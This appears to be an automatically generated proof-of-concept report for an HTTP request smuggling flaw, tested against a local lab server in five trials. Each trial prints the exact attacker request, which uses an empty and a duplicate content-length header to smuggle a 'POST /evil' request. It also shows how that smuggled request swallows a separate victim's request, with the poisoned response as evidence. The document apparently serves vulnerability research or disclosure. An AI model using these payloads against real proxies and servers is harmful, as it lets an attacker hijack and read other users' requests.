# PoC evidence: vuln-vuln

- Generated: `2026-12-14T20:32:08.400065+00:00`
- Target: `127.0.0.1:18223`
- Mode: `positive`
- Trials: `5`
- Trials meeting expectation: `5`
- Cross-user effect observed: `5`
- Delay between attacker and victim: `20.0 ms`

## Baseline clean GET

- Status: `200`
- OK: `True`
- Request len/sha256: `56` / `0c5b8811011751ece71021192c0dec8611c564c310c6fd9206bf428aa311eb32`
- Response len/sha256: `287` / `3162b0c3afcb5a7e58bf8df02bc2053f77afe99b2cf24a7b5d076197956a5cc8`

```text
"R0VUIC9iYXNlbGluZSBIVFRQLzEuMQ0KaG9zdDogbGFiDQpjb25uZWN0aW9uOiBjbG9zZQ0KDQo="
```

## Trials

### `t0`

- Frontend client ports: attacker `58646`, victim `58648`
- Attacker response status: `200`
- Victim response status: `200`
- Checks: `{"attacker_outer_ok": true, "backend_peer_port_same": true, "cross_user_effect": true, "separate_frontend_connections": true, "victim_clean": false, "victim_poisoned": true}`
- Expectation met: `True`

Attacker request (exact bytes in JSON as base64):

```text
"GET /outer-t0 HTTP/1.1\r\nhost: lab\r\ncontent-length: \r\ncontent-length: 57\r\n\r\nPOST /evil-t0 HTTP/1.1\r\nhost: lab\r\ncontent-length: 38\r\n\r\n"
```

Victim request (exact bytes in JSON as base64):

```text
"GET /victim-t0 HTTP/1.1\r\nhost: lab\r\nconnection: close\r\n\r\n"
```

Victim response summary:

```json
{
  "body_text": "{\"headers\":[[\"aG9zdA==\",\"bGFi\"],[\"Y29udGVudC1sZW5ndGg=\",\"Mzg=\"]],\"method\":\"UE9TVA==\",\"version\":\"MS4x\",\"uri\":\"L2V2aWwtdDA=\",\"body\":\"R0VUIC92aWN0aW0tdDAgSFRUUC8xLjENCmhvc3Q6IGxhYg0KDQo=\",\"peer_addr\":\"192.168.128.4\",\"peer_port\":49970}",
  "echo": {
    "body": "GET /victim-t0 HTTP/1.1\r\nhost: lab\r\n\r\n",
    "headers": [
      [
        "host",
        "lab"
      ],
      [
        "content-length",
        "38"
      ]
    ],
    "method": "POST",
    "peer_addr": "192.168.128.4",
    "peer_port": 49970,
    "uri": "/evil-t0",
    "version": "1.1"
  },
  "headers": {
    "connection": [
      "close"
    ],
    "content-length": [
      "231"
    ],
    "date": [
      "Mon, 14 Dec 2026 20:32:07 GMT"
    ],
    "server": [
      "WEBrick/1.8.1 (Ruby/3.3.14/2026-11-19)"
    ]
  },
  "status": 200,
  "status_line": "HTTP/1.1 200 OK"
}
```

### `t1`

- Frontend client ports: attacker `58658`, victim `58674`
- Attacker response status: `200`
- Victim response status: `200`
- Checks: `{"attacker_outer_ok": true, "backend_peer_port_same": true, "cross_user_effect": true, "separate_frontend_connections": true, "victim_clean": false, "victim_poisoned": true}`
- Expectation met: `True`

Attacker request (exact bytes in JSON as base64):

```text
"GET /outer-t1 HTTP/1.1\r\nhost: lab\r\ncontent-length: \r\ncontent-length: 57\r\n\r\nPOST /evil-t1 HTTP/1.1\r\nhost: lab\r\ncontent-length: 38\r\n\r\n"
```

Victim request (exact bytes in JSON as base64):

```text
"GET /victim-t1 HTTP/1.1\r\nhost: lab\r\nconnection: close\r\n\r\n"
```

Victim response summary:

```json
{
  "body_text": "{\"headers\":[[\"aG9zdA==\",\"bGFi\"],[\"Y29udGVudC1sZW5ndGg=\",\"Mzg=\"]],\"method\":\"UE9TVA==\",\"version\":\"MS4x\",\"uri\":\"L2V2aWwtdDE=\",\"body\":\"R0VUIC92aWN0aW0tdDEgSFRUUC8xLjENCmhvc3Q6IGxhYg0KDQo=\",\"peer_addr\":\"192.168.128.4\",\"peer_port\":49970}",
  "echo": {
    "body": "GET /victim-t1 HTTP/1.1\r\nhost: lab\r\n\r\n",
    "headers": [
      [
        "host",
        "lab"
      ],
      [
        "content-length",
        "38"
      ]
    ],
    "method": "POST",
    "peer_addr": "192.168.128.4",
    "peer_port": 49970,
    "uri": "/evil-t1",
    "version": "1.1"
  },
  "headers": {
    "connection": [
      "close"
    ],
    "content-length": [
      "231"
    ],
    "date": [
      "Mon, 14 Dec 2026 20:32:08 GMT"
    ],
    "server": [
      "WEBrick/1.8.1 (Ruby/3.3.14/2026-11-19)"
    ]
  },
  "status": 200,
  "status_line": "HTTP/1.1 200 OK"
}
```

### `t2`

- Frontend client ports: attacker `58690`, victim `58692`
- Attacker response status: `200`
- Victim response status: `200`
- Checks: `{"attacker_outer_ok": true, "backend_peer_port_same": true, "cross_user_effect": true, "separate_frontend_connections": true, "victim_clean": false, "victim_poisoned": true}`
- Expectation met: `True`

Attacker request (exact bytes in JSON as base64):

```text
"GET /outer-t2 HTTP/1.1\r\nhost: lab\r\ncontent-length: \r\ncontent-length: 57\r\n\r\nPOST /evil-t2 HTTP/1.1\r\nhost: lab\r\ncontent-length: 38\r\n\r\n"
```

Victim request (exact bytes in JSON as base64):

```text
"GET /victim-t2 HTTP/1.1\r\nhost: lab\r\nconnection: close\r\n\r\n"
```

Victim response summary:

```json
{
  "body_text": "{\"headers\":[[\"aG9zdA==\",\"bGFi\"],[\"Y29udGVudC1sZW5ndGg=\",\"Mzg=\"]],\"method\":\"UE9TVA==\",\"version\":\"MS4x\",\"uri\":\"L2V2aWwtdDI=\",\"body\":\"R0VUIC92aWN0aW0tdDIgSFRUUC8xLjENCmhvc3Q6IGxhYg0KDQo=\",\"peer_addr\":\"192.168.128.4\",\"peer_port\":49970}",
  "echo": {
    "body": "GET /victim-t2 HTTP/1.1\r\nhost: lab\r\n\r\n",
    "headers": [
      [
        "host",
        "lab"
      ],
      [
        "content-length",
        "38"
      ]
    ],
    "method": "POST",
    "peer_addr": "192.168.128.4",
    "peer_port": 49970,
    "uri": "/evil-t2",
    "version": "1.1"
  },
  "headers": {
    "connection": [
      "close"
    ],
    "content-length": [
      "231"
    ],
    "date": [
      "Mon, 14 Dec 2026 20:32:08 GMT"
    ],
    "server": [
      "WEBrick/1.8.1 (Ruby/3.3.14/2026-11-19)"
    ]
  },
  "status": 200,
  "status_line": "HTTP/1.1 200 OK"
}
```

### `t3`

- Frontend client ports: attacker `58706`, victim `58716`
- Attacker response status: `200`
- Victim response status: `200`
- Checks: `{"attacker_outer_ok": true, "backend_peer_port_same": true, "cross_user_effect": true, "separate_frontend_connections": true, "victim_clean": false, "victim_poisoned": true}`
- Expectation met: `True`

Attacker request (exact bytes in JSON as base64):

```text
"GET /outer-t3 HTTP/1.1\r\nhost: lab\r\ncontent-length: \r\ncontent-length: 57\r\n\r\nPOST /evil-t3 HTTP/1.1\r\nhost: lab\r\ncontent-length: 38\r\n\r\n"
```

Victim request (exact bytes in JSON as base64):

```text
"GET /victim-t3 HTTP/1.1\r\nhost: lab\r\nconnection: close\r\n\r\n"
```

Victim response summary:

```json
{
  "body_text": "{\"headers\":[[\"aG9zdA==\",\"bGFi\"],[\"Y29udGVudC1sZW5ndGg=\",\"Mzg=\"]],\"method\":\"UE9TVA==\",\"version\":\"MS4x\",\"uri\":\"L2V2aWwtdDM=\",\"body\":\"R0VUIC92aWN0aW0tdDMgSFRUUC8xLjENCmhvc3Q6IGxhYg0KDQo=\",\"peer_addr\":\"192.168.128.4\",\"peer_port\":49970}",
  "echo": {
    "body": "GET /victim-t3 HTTP/1.1\r\nhost: lab\r\n\r\n",
    "headers": [
      [
        "host",
        "lab"
      ],
      [
        "content-length",
        "38"
      ]
    ],
    "method": "POST",
    "peer_addr": "192.168.128.4",
    "peer_port": 49970,
    "uri": "/evil-t3",
    "version": "1.1"
  },
  "headers": {
    "connection": [
      "close"
    ],
    "content-length": [
      "231"
    ],
    "date": [
      "Mon, 14 Dec 2026 20:32:08 GMT"
    ],
    "server": [
      "WEBrick/1.8.1 (Ruby/3.3.14/2026-11-19)"
    ]
  },
  "status": 200,
  "status_line": "HTTP/1.1 200 OK"
}
```

### `t4`

- Frontend client ports: attacker `58724`, victim `58738`
- Attacker response status: `200`
- Victim response status: `200`
- Checks: `{"attacker_outer_ok": true, "backend_peer_port_same": true, "cross_user_effect": true, "separate_frontend_connections": true, "victim_clean": false, "victim_poisoned": true}`
- Expectation met: `True`

Attacker request (exact bytes in JSON as base64):

```text
"GET /outer-t4 HTTP/1.1\r\nhost: lab\r\ncontent-length: \r\ncontent-length: 57\r\n\r\nPOST /evil-t4 HTTP/1.1\r\nhost: lab\r\ncontent-length: 38\r\n\r\n"
```

Victim request (exact bytes in JSON as base64):

```text
"GET /victim-t4 HTTP/1.1\r\nhost: lab\r\nconnection: close\r\n\r\n"
```

Victim response summary:

```json
{
  "body_text": "{\"headers\":[[\"aG9zdA==\",\"bGFi\"],[\"Y29udGVudC1sZW5ndGg=\",\"Mzg=\"]],\"method\":\"UE9TVA==\",\"version\":\"MS4x\",\"uri\":\"L2V2aWwtdDQ=\",\"body\":\"R0VUIC92aWN0aW0tdDQgSFRUUC8xLjENCmhvc3Q6IGxhYg0KDQo=\",\"peer_addr\":\"192.168.128.4\",\"peer_port\":49970}",
  "echo": {
    "body": "GET /victim-t4 HTTP/1.1\r\nhost: lab\r\n\r\n",
    "headers": [
      [
        "host",
        "lab"
      ],
      [
        "content-length",
        "38"
      ]
    ],
    "method": "POST",
    "peer_addr": "192.168.128.4",
    "peer_port": 49970,
    "uri": "/evil-t4",
    "version": "1.1"
  },
  "headers": {
    "connection": [
      "close"
    ],
    "content-length": [
      "231"
    ],
    "date": [
      "Mon, 14 Dec 2026 20:32:08 GMT"
    ],
    "server": [
      "WEBrick/1.8.1 (Ruby/3.3.14/2026-11-19)"
    ]
  },
  "status": 200,
  "status_line": "HTTP/1.1 200 OK"
}
```
